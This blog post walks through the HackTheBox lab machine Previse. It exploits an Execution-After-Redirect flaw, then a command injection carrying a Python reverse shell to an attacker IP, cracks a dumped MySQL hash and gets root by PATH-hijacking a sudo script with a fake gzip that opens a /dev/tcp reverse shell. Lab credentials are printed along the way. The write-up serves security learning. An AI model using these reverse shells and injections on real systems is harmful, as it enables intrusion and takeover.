---
title: "Hackthebox Previse Walkthrough"
description: "Hackthebox Previse Walkthrough"
date: 2026-11-04 21:19:05 +0530
categories: [Walkthrough]
tags: [hackthebox,Previse,Walkthrough,Linux]
image :
    path : /assets/img/previse/banner.png
---

- Previse is a Linux Easy Level Machine . an Execution-After-Redirect flaw lets me create an account on a page i was never meant to reach , a command injection in the log handler gives a shell , and a reused cracked password plus a PATH-hijackable sudo script gives root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap .

```
$ nmap -sC -sV -p- 10.129.95.185 --min-rate=5000 -oN previse.nmap

22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.29
|_http-title: Previse Login
```

- the site redirects everything to `login.php` . but when i request a protected page like `accounts.php` directly , the server sends a `302` yet still returns the full page body in the response .

![](/assets/img/previse/20260204134515.png)
![](/assets/img/previse/20260204134638.png)
![](/assets/img/previse/20260204134734.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- that's Execution After Redirect ( EAR ) : the developer wrote the `header("Location: ...")` redirect but forgot the `exit()` , so PHP keeps running the code below it . the large content-length on the "redirected" responses is the tell . that means i can POST to `accounts.php` and actually create a user , despite never logging in .

![](/assets/img/previse/20260204140227.png)
![](/assets/img/previse/20260204140218.png)
![](/assets/img/previse/20260204140314.png)

```
$ curl -X POST http://10.129.95.185/accounts.php \
  -H "Cookie: PHPSESSID=..." \
  -d "username=pentester&password=password123&confirm=password123"
... Success! User was added!
```

![](/assets/img/previse/20260204140735.png)
![](/assets/img/previse/20260204141737.png)
![](/assets/img/previse/20260204142258.png)

- now logged in , i download the site backup from the Files page and read the source . `config.php` has the MySQL root password , and `logs.php` passes a `delim` POST parameter straight into `exec("/usr/bin/python /opt/scripts/log_process.py {$_POST['delim']}")` .

![](/assets/img/previse/20260204142855.png)
![](/assets/img/previse/20260204143026.png)
![](/assets/img/previse/20260204143012.png)

- that's a textbook command injection . i append a python reverse shell to the delim value .

![](/assets/img/previse/20260204143138.png)
![](/assets/img/previse/20260204143913.png)
![](/assets/img/previse/20260204144024.png)

```
delim=comma;python3 -c 'import socket,os,pty;s=socket.socket(...);s.connect(("10.10.17.222",4444)); ...;pty.spawn("/bin/bash")'
```

![](/assets/img/previse/20260204145115.png)

- shell as www-data . i log into MySQL with the config password and dump the accounts table .

```
www-data@previse:/var/www/html$ mysql -u root -p   # mySQL_p@ssw0rd!:)
mysql> select * from accounts;
| m4lwhere | $1$🧂llol$DQpmdvnb7EeuO6UaqRItf. |
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- that's an md5crypt hash . hashcat chews through it .

```
$ hashcat -m 500 hash.txt rockyou.txt
...:ilovecody112235!
```

- `m4lwhere : ilovecody112235!` works over SSH . `sudo -l` shows a backup script .

![](/assets/img/previse/20260204150730.png)

```
m4lwhere@previse:~$ sudo -l
    (root) /opt/scripts/access_backup.sh
```

- the script calls `gzip` with no absolute path . so i prepend a writable directory to `PATH` , drop a malicious `gzip` there , and run the script as root .

```
cd /tmp
echo "bash -i >& /dev/tcp/10.10.17.222/4445 0>&1" > gzip
chmod +x gzip
export PATH=/tmp:$PATH
sudo /opt/scripts/access_backup.sh
```

![](/assets/img/previse/20260204152004.png)

```
root@previse:/tmp# cat /root/root.txt
```

- Previse done . EAR to register , command injection for the shell , a cracked DB password , and a classic relative-path PATH hijack in a sudo script for root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
